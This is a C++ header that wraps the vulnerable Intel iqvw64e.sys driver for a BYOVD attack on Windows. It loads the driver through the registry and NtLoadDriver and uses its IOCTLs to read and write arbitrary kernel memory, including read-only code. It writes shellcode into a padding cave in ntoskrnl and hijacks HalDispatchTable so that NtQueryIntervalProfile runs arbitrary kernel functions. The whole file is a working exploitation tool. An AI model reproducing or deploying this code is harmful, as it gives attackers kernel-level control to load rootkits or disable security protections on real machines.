#pragma once
// Intel Network Adapter Diagnostics Driver (iqvw64e.sys) BYOVD wrapper.
//
// Key design: MmGetPhysicalAddress returns 0 for user-mode VAs since Win10 1703.
// We therefore NEVER take physical addresses of user allocations.
// Instead we find a 0xCC padding cave in ntoskrnl .text and write shellcode
// there via physical re-mapping (GetPhys on a kernel VA always works).
// MmCopyMemory supports user-mode TargetAddress for kernel→user reads.

#define WIN32_LEAN_AND_MEAN
#include <Windows.h>
#include <winternl.h>
#include <Psapi.h>
#include <string>
#include <vector>
#include <fstream>
#include <cstdint>
#pragma comment(lib, "Psapi.lib")
#pragma comment(lib, "ntdll.lib")

extern "C" NTSTATUS NTAPI NtLoadDriver(PUNICODE_STRING);
extern "C" NTSTATUS NTAPI NtUnloadDriver(PUNICODE_STRING);
extern "C" NTSTATUS NTAPI RtlAdjustPrivilege(ULONG, BOOLEAN, BOOLEAN, PBOOLEAN);
extern "C" NTSTATUS NTAPI NtQueryIntervalProfile(ULONG, PULONG);

namespace intdrv {

constexpr DWORD   IOCTL    = 0x80862007;
constexpr wchar_t DEV[]    = L"\\\\.\\Nal";
constexpr wchar_t REGKEY[] = L"SYSTEM\\CurrentControlSet\\Services\\Nal";
constexpr wchar_t REGPTH[] = L"\\Registry\\Machine\\SYSTEM\\CurrentControlSet\\Services\\Nal";

static HANDLE hDev = INVALID_HANDLE_VALUE;

#pragma pack(push, 1)
struct CopyBuf  { uint64_t op, rsv, src, dst, len; };
struct PhysBuf  { uint64_t op, rsv, phys, virt; };
struct MapBuf   { uint64_t op, rsv, ret, virt, phys; uint32_t sz; };
struct UnmapBuf { uint64_t op, r1, r2, virt, r3; uint32_t sz; };
#pragma pack(pop)

struct CallParams { uint64_t fn, a0, a1, a2, a3, result; };

// Shellcode: called as HalQuerySystemInformation, reads CallParams from kParamsAddr
// embedded at offset 12, calls fn(a0..a3), stores result, returns STATUS_SUCCESS.
static const uint8_t kSC[] = {
    0x55, 0x48,0x8B,0xEC,                       // push rbp; mov rbp,rsp
    0x53, 0x56,                                  // push rbx; push rsi
    0x48,0x83,0xEC,0x30,                         // sub rsp,30h
    0x48,0xBB,                                   // mov rbx, kParamsAddr  (patched at +12)
    0,0,0,0,0,0,0,0,
    0x48,0x8B,0x03,                              // mov rax,[rbx]      fn
    0x48,0x8B,0x4B,0x08,                         // mov rcx,[rbx+08]   a0
    0x48,0x8B,0x53,0x10,                         // mov rdx,[rbx+10h]  a1
    0x4C,0x8B,0x43,0x18,                         // mov r8, [rbx+18h]  a2
    0x4C,0x8B,0x4B,0x20,                         // mov r9, [rbx+20h]  a3
    0xFF,0xD0,                                   // call rax
    0x48,0x89,0x43,0x28,                         // mov [rbx+28h],rax  result
    0x48,0x83,0xC4,0x30,                         // add rsp,30h
    0x5E,0x5B,0x5D,                              // pop rsi; pop rbx; pop rbp
    0x33,0xC0,0xC3                               // xor eax,eax; ret
};
constexpr size_t kSCParamOff = 12;
constexpr size_t kSCSz       = sizeof(kSC);
constexpr size_t kParamSz    = sizeof(CallParams);
constexpr size_t kCaveNeeded = kSCSz + kParamSz; // ~103 bytes

static bool Ioctl(void* b, DWORD sz) {
    DWORD r=0; return DeviceIoControl(hDev,IOCTL,b,sz,b,sz,&r,nullptr);
}

// MemCopy: MmCopyMemory(dst,src,len) — both user and kernel VAs accepted.
static bool MemCopy(uint64_t dst, uint64_t src, uint64_t len) {
    CopyBuf b{0x33,0,src,dst,len}; return Ioctl(&b,sizeof(b));
}
// GetPhys: MmGetPhysicalAddress(kva) — KERNEL VAs only on Win10 1703+.
static bool GetPhys(uint64_t kva, uint64_t* pa) {
    PhysBuf b{0x37,0,0,kva};
    if (!Ioctl(&b,sizeof(b))) return false;
    *pa=b.phys; return *pa!=0;
}
// MapIo: MmMapIoSpace(pa,sz,MmCached) — returns new kernel VA.
static uint64_t MapIo(uint64_t pa, uint32_t sz) {
    MapBuf b{0x3B,0,0,0,pa,sz}; return Ioctl(&b,sizeof(b))?b.virt:0;
}
static bool UnmapIo(uint64_t va, uint32_t sz) {
    UnmapBuf b{0x3F,0,0,va,0,sz}; return Ioctl(&b,sizeof(b));
}

// ReadMem: kernel VA → user buffer via MmCopyMemory (user-mode TargetAddress OK per MSDN).
static bool ReadMem(uint64_t src, void* dst, uint32_t sz) {
    return MemCopy(reinterpret_cast<uint64_t>(dst), src, sz);
}

// WriteRO: write user buffer to ANY kernel VA (including read-only .text) via
// physical alias — GetPhys works for kernel VAs, MapIo creates a writable alias.
static bool WriteRO(uint64_t dst, const void* src, uint32_t sz) {
    uint64_t pa=0;
    if (!GetPhys(dst,&pa)||!pa) { wprintf(L"[!] WriteRO GetPhys(0x%llX) failed\n",dst); return false; }
    uint64_t m=MapIo(pa,sz);
    if (!m) { wprintf(L"[!] WriteRO MapIo failed\n"); return false; }
    bool ok=MemCopy(m,reinterpret_cast<uint64_t>(src),sz);
    UnmapIo(m,sz); return ok;
}
static bool WriteMem(uint64_t dst, const void* src, uint64_t sz) {
    return WriteRO(dst, src, static_cast<uint32_t>(sz));
}

static uint64_t GetNtBase() {
    LPVOID d[1024]; DWORD n=0;
    if (!EnumDeviceDrivers(d,sizeof(d),&n)) return 0;
    for (DWORD i=0;i<n/sizeof(LPVOID);i++){
        char nm[MAX_PATH]{}; GetDeviceDriverBaseNameA(d[i],nm,MAX_PATH);
        if (!_stricmp(nm,"ntoskrnl.exe")||!_stricmp(nm,"ntkrnlpa.exe"))
            return (uint64_t)d[i];
    }
    return 0;
}
static uint64_t GetNtExport(uint64_t kbase, const char* name) {
    wchar_t sys[MAX_PATH]; GetSystemDirectoryW(sys,MAX_PATH);
    std::wstring path=std::wstring(sys)+L"\\ntoskrnl.exe";
    HMODULE m=LoadLibraryExW(path.c_str(),nullptr,DONT_RESOLVE_DLL_REFERENCES);
    if (!m) return 0;
    auto p=(uint64_t)GetProcAddress(m,name);
    uint64_t off=p?p-(uint64_t)m:0; FreeLibrary(m);
    return off?kbase+off:0;
}

// Scan on-disk ntoskrnl for `needed` consecutive 0xCC bytes in a code section.
static uint64_t FindCave(uint64_t kbase, size_t needed) {
    wchar_t sys[MAX_PATH]; GetSystemDirectoryW(sys,MAX_PATH);
    std::wstring path=std::wstring(sys)+L"\\ntoskrnl.exe";
    std::ifstream f(path,std::ios::binary|std::ios::ate);
    if (!f) return 0;
    size_t fsz=(size_t)f.tellg(); f.seekg(0);
    std::vector<uint8_t> raw(fsz);
    f.read((char*)raw.data(),fsz);

    auto* dos=(IMAGE_DOS_HEADER*)raw.data();
    auto* nt=(IMAGE_NT_HEADERS64*)(raw.data()+dos->e_lfanew);
    auto* sec=IMAGE_FIRST_SECTION(nt);
    for (WORD i=0;i<nt->FileHeader.NumberOfSections;i++,sec++){
        if (!(sec->Characteristics&IMAGE_SCN_CNT_CODE)||!sec->SizeOfRawData) continue;
        size_t run=0,start=0;
        for (size_t j=0;j<sec->SizeOfRawData;j++){
            if (raw[sec->PointerToRawData+j]==0xCC){ if(!run)start=j; if(++run>=needed) return kbase+sec->VirtualAddress+start; }
            else run=0;
        }
    }
    return 0;
}

// Execute fn(a0..a3) in kernel via HalDispatchTable[1] + NtQueryIntervalProfile.
// Shellcode is placed in a 0xCC padding cave in ntoskrnl .text (already executable).
// All R/W uses kernel-side operations only — no user-mode physical addresses.
static uint64_t CallKernel(uint64_t fn, uint64_t a0=0, uint64_t a1=0, uint64_t a2=0, uint64_t a3=0) {
    uint64_t ntBase = GetNtBase();
    if (!ntBase) { wprintf(L"[!] CK: ntBase=0\n"); return 0; }

    uint64_t cave = FindCave(ntBase, kCaveNeeded);
    if (!cave) { wprintf(L"[!] CK: no cave\n"); return 0; }
    wprintf(L"[*] CK: cave @ 0x%llX\n", cave);

    // Verify the cave is actually 0xCC in the live kernel (sanity check)
    std::vector<uint8_t> live(kCaveNeeded,0);
    ReadMem(cave, live.data(), (uint32_t)kCaveNeeded);
    for (size_t i=0;i<kSCSz;i++){
        if (live[i]!=0xCC){ wprintf(L"[!] CK: cave byte[%zu]=0x%02X (not 0xCC)\n",i,live[i]); return 0; }
    }

    // Build patched shellcode — embed KERNEL address of params slot
    uint64_t kParamsAddr = cave + kSCSz;
    uint8_t sc[kSCSz]; memcpy(sc,kSC,kSCSz);
    memcpy(sc+kSCParamOff, &kParamsAddr, 8);

    // Write shellcode and initial params into the cave
    if (!WriteRO(cave, sc, (uint32_t)kSCSz)) { wprintf(L"[!] CK: write shellcode failed\n"); return 0; }
    CallParams params{fn,a0,a1,a2,a3,0};
    if (!WriteRO(kParamsAddr, &params, (uint32_t)kParamSz)) { wprintf(L"[!] CK: write params failed\n"); return 0; }

    // Patch HalDispatchTable[1] → cave
    uint64_t halDisp = GetNtExport(ntBase,"HalDispatchTable") + 8;
    uint64_t orig=0;
    ReadMem(halDisp, &orig, 8);
    wprintf(L"[*] CK: HalDisp[1]=0x%llX\n", orig);
    if (!orig) { wprintf(L"[!] CK: ReadMem HalDisp failed\n"); WriteRO(cave,live.data(),(uint32_t)kCaveNeeded); return 0; }

    WriteRO(halDisp, &cave, 8);
    ULONG interval=0;
    NtQueryIntervalProfile(0x1337, &interval);
    WriteRO(halDisp, &orig, 8);  // restore immediately

    // Read result back (params still in cave, same kernel address)
    uint64_t result=0;
    ReadMem(kParamsAddr + offsetof(CallParams,result), &result, 8);
    wprintf(L"[*] CK: result=0x%llX\n", result);

    // Restore cave to 0xCC
    WriteRO(cave, live.data(), (uint32_t)kCaveNeeded);
    return result;
}

// ---- registry helpers ----
static bool SetReg(const wchar_t* sub, const wchar_t* name, DWORD type, const void* data, DWORD sz){
    HKEY k=nullptr;
    if (RegCreateKeyExW(HKEY_LOCAL_MACHINE,sub,0,nullptr,0,KEY_SET_VALUE,nullptr,&k,nullptr)!=ERROR_SUCCESS) return false;
    bool ok=RegSetValueExW(k,name,0,type,(const BYTE*)data,sz)==ERROR_SUCCESS;
    RegCloseKey(k); return ok;
}
static bool IsAdmin(){
    BOOL a=FALSE; PSID s=nullptr;
    SID_IDENTIFIER_AUTHORITY auth=SECURITY_NT_AUTHORITY;
    if (AllocateAndInitializeSid(&auth,2,SECURITY_BUILTIN_DOMAIN_RID,DOMAIN_ALIAS_RID_ADMINS,0,0,0,0,0,0,&s)){
        CheckTokenMembership(nullptr,s,&a); FreeSid(s);
    }
    return a!=FALSE;
}

// ---- Intel driver load/unload ----
static bool Load(const std::wstring& sysPath){
    if (!IsAdmin()){ wprintf(L"[!] Not Administrator\n"); return false; }
    RegDeleteTreeW(HKEY_LOCAL_MACHINE,REGKEY);
    BOOLEAN prev=FALSE; RtlAdjustPrivilege(10,TRUE,FALSE,&prev);
    std::wstring ntPath=L"\\??\\"+sysPath;
    wprintf(L"[*] ImagePath: %s\n",ntPath.c_str());
    DWORD type=1,start=3,err=1;
    if (!SetReg(REGKEY,L"ImagePath",REG_EXPAND_SZ,ntPath.c_str(),(DWORD)((ntPath.size()+1)*2))||
        !SetReg(REGKEY,L"Type",REG_DWORD,&type,4)||
        !SetReg(REGKEY,L"Start",REG_DWORD,&start,4)||
        !SetReg(REGKEY,L"ErrorControl",REG_DWORD,&err,4)){
        wprintf(L"[!] Registry write failed: %lu\n",GetLastError()); return false;
    }
    UNICODE_STRING us{}; RtlInitUnicodeString(&us,const_cast<PWSTR>(REGPTH));
    NTSTATUS st=NtLoadDriver(&us);
    wprintf(L"[*] NtLoadDriver: 0x%08X\n",(uint32_t)st);
    if (!NT_SUCCESS(st)&&st!=(NTSTATUS)0xC0000010){
        RegDeleteTreeW(HKEY_LOCAL_MACHINE,REGKEY); return false;
    }
    hDev=CreateFileW(DEV,GENERIC_READ|GENERIC_WRITE,0,nullptr,OPEN_EXISTING,FILE_ATTRIBUTE_NORMAL,nullptr);
    if (hDev==INVALID_HANDLE_VALUE){ wprintf(L"[!] CreateFile(Nal) failed: %lu\n",GetLastError()); return false; }
    return true;
}
static void Unload(){
    if (hDev!=INVALID_HANDLE_VALUE){ CloseHandle(hDev); hDev=INVALID_HANDLE_VALUE; }
    BOOLEAN prev=FALSE; RtlAdjustPrivilege(10,TRUE,FALSE,&prev);
    UNICODE_STRING us{}; RtlInitUnicodeString(&us,const_cast<PWSTR>(REGPTH));
    NtUnloadDriver(&us);
    RegDeleteTreeW(HKEY_LOCAL_MACHINE,REGKEY);
}

} // namespace intdrv
